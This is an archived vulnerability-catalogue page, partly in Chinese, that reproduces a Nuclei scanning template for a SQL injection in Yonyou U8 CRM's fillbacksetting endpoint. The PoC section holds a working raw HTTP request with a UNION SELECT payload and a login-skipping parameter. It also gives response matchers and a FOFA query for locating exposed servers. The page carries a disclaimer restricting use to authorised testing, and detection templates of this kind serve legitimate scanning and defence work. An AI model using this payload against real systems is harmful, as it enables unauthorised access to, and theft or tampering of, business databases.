---
title: 'yonyou-u8-crm-sqli: UFIDA U8 CRM cfillbacksetting.php - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou-u8-crm
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-sqli.yaml
biupoc_url: https://poc.biu.life/ti/qUDCM5UYSF3t-z4vzUtyI0I7iqU8qRRt4ORkI1QeCtjEabQptwDCN2ytpkj-HfBstekMMPIehYh5kQPsQDso-jOubtDhQazJlc4PtDLjV_6sZkAm_gISRknF1O48
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.3
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-tb-sqli.yaml
---

# yonyou-u8-crm-sqli: UFIDA U8 CRM cfillbacksetting.php - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/qUDCM5UYSF3t-z4vzUtyI0I7iqU8qRRt4ORkI1QeCtjEabQptwDCN2ytpkj-HfBstekMMPIehYh5kQPsQDso-jOubtDhQazJlc4PtDLjV_6sZkAm_gISRknF1O48) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou-u8-crm
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

UFIDA U8-CRM system /config/fillbacksetting.php contains an SQL injection vulnerability, which allows attackers to manipulate the database through maliciously constructed SQL statements, resulting in data leaks, tampering or destruction, and seriously threatening system security.

## PoC

```yaml
id: yonyou-u8-crm-sqli

info:
  name: UFIDA U8 CRM cfillbacksetting.php - SQL Injection
  author: s4e-io
  severity: high
  description: |
    UFIDA U8-CRM system /config/fillbacksetting.php contains an SQL injection vulnerability, which allows attackers to manipulate the database through maliciously constructed SQL statements, resulting in data leaks, tampering or destruction, and seriously threatening system security.
  reference:
    - https://github.com/wy876/POC/blob/main/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-CRM%E7%B3%BB%E7%BB%9Ffillbacksetting.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: title="用友U8CRM"
  tags: yonyou,u8-crm,sqli,vuln

http:
  - raw:
      - |
        GET /config/fillbacksettingedit.php?DontCheckLogin=1&action=edit&id=1+UNION+ALL+SELECT+NULL,NULL,NULL,NULL,@@VERSION,NULL,NULL--+ HTTP/1.1
        Host: {{Hostname}}
        Cookie: PHPSESSID=bgsesstimeout-;

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - "src_obj_type\":\"businesInfo\",\"src_fld"

      - type: regex
        part: body
        negative: true
        regex:
          - "src_fld\":null"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100c61b0f4b7a90e592143eb9f6c3167b097e06f6cba1296257768ae7ac7dbe8c89022100afa77ed5c0f17de8002d0cd6da39492bc834c8b2d3596448c56740fabe69ac54:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-sqli-ufida-u8-crm-cfillbacksetting-php-sql-injection.yaml`](../../pocs/2025/2025_yonyou-u8-crm-sqli-ufida-u8-crm-cfillbacksetting-php-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-sqli.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-sqli.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.3
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-tb-sqli.yaml
